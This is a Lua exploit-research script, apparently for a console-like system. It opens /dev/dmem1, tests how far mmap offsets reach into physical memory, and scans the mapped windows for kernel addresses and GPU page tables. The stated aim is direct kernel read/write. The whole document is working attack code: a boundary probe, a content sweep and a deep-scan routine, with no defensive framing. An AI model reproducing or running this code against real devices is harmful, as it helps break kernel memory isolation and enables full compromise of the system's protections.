-- Characterize the DMEM ownership-gap aperture:
--  (A) BOUNDARY: how high an offset will mmap accept? If it reaches kernel-RAM physical -> direct CPU kR/W.
--  (B) CONTENT SWEEP: sample first 4KB of each 64MB window across the mappable range; deep-scan non-empty
--      windows for kernel VAs (>=ffffffff80000000) and dense GPU-PTE pages (valid-bit arrays) == GPU page table.
syscall.resolve({ getpid=20, open=5, ioctl=54, mmap=0x1dd, munmap=73, set_chicken_switches=0x283 })
local function num(x) if type(x)=="number" then return x end return x:tonumber() end
local function errs() if get_error_string then return tostring(get_error_string()) end return "?" end
local function p(...) print(string.format(...)) end
local BAD=num(uint64("0xffffffffffffffff"))
local fd
local FLAGS2M = num(uint64("0x15000001"))   -- MAP_SHARED | MAP_ALIGNED(21)

local function trymap(off,size,flags)
  local va=uint64(syscall.mmap(0,size,3,flags,fd,uint64(off)))
  if num(va)==BAD or num(va)<=0 then return nil,errs() end
  return va
end

-- deep scan a mapped 2MB window: kVA hits + per-4KB-page PTE-valid counts (dense page => PT)
local function deep(va,base)
  local khits,pdense={},{}
  for pg=0,0x200000-1,0x1000 do
    local s=memory.read_buffer(va+pg,0x1000)
    local n=#s; local i=1; local valid=0
    while i+7<=n do
      local b1,b2,b3,b4,b5,b6,b7,b8=s:byte(i,i+7)
      if b8==0xff and b7==0xff and b6==0xff and b5==0xff and b4>=0x80 then
        if #khits<40 then
          local lo=b1+b2*0x100+b3*0x10000+b4*0x1000000
          khits[#khits+1]=string.format("+%#x: ffffffff%08x",base+pg+i-1,lo)
        end
      end
      -- PTE: valid bit0, phys in bytes2..6 (<2^48), top byte(s) small flags
      if (b1%2)==1 and b8==0 and (b4~=0 or b5~=0 or b6~=0) then valid=valid+1 end
      i=i+8
    end
    if valid>=256 then pdense[#pdense+1]=string.format("+%#x pte_valid=%d",base+pg,valid) end
  end
  return khits,pdense
end

function main()
  p("[AP] pid=%d",num(syscall.getpid()))
  num(syscall.set_chicken_switches(1))
  local pbuf=memory.alloc(0x20); memory.write_buffer(pbuf,"/dev/dmem1\0")
  fd=num(syscall.open(pbuf,2))
  if num(fd)<0 then p("[AP] open fail %s",errs()); return end
  p("[AP] dmem1 fd=%d",num(fd))

  -- (A) boundary probe at escalating offsets (1 page each)
  p("[AP] --- boundary (1-page map test) ---")
  local probes={0x0,0x40000000,0x80000000,0x100000000,0x180000000,0x200000000,
                0x280000000,0x300000000,0x380000000,0x3c0000000,0x400000000,0x600000000,0x800000000}
  local top=0
  for _,o in ipairs(probes) do
    local va,e=trymap(o,0x4000,num(uint64("0x0e000001")))  -- 16KB align
    if va then p("[AP] off %#014x : MAP ok", o); num(syscall.munmap(va,0x4000)); top=o
    else p("[AP] off %#014x : FAIL (%s)", o, e) end
  end
  p("[AP] highest mappable probed = %#x", top)

  -- (B) content sweep: sample 16KB per 32MB window across the whole carve (0..5GB)
  local SWTOP=num(uint64("0x140000000"))
  p("[AP] --- content sweep (16KB sample / 32MB) up to %#x ---", SWTOP)
  local STEP=0x2000000
  local nwin=0; local hot={}
  local o=0
  while o<=SWTOP do
    local va=trymap(o,0x4000,num(uint64("0x0e000001")))  -- 16KB map, align 14
    if va then
      nwin=nwin+1
      local s=memory.read_buffer(va,0x4000)
      local any=false
      for i=1,#s do if s:byte(i)~=0 then any=true break end end
      num(syscall.munmap(va,0x4000))
      if any and o~=0 then hot[#hot+1]=o end
    end
    o=o+STEP
  end
  p("[AP] sampled %d windows; %d non-empty (excl off0)", nwin, #hot)
  for _,ho in ipairs(hot) do p("[AP] HOT window %#x", ho) end

  -- deep scan each hot window (map full 2MB)
  for _,ho in ipairs(hot) do
    local va=trymap(ho,0x200000,FLAGS2M)
    if va then
      local kh,pd=deep(va,ho)
      num(syscall.munmap(va,0x200000))
      p("[AP] deep %#x: kVA=%d densePTE=%d", ho, #kh, #pd)
      for _,h in ipairs(kh) do p("     %s",h) end
      for _,d in ipairs(pd) do p("     PTPAGE %s",d) end
    end
  end
  p("[AP] done")
end
main()
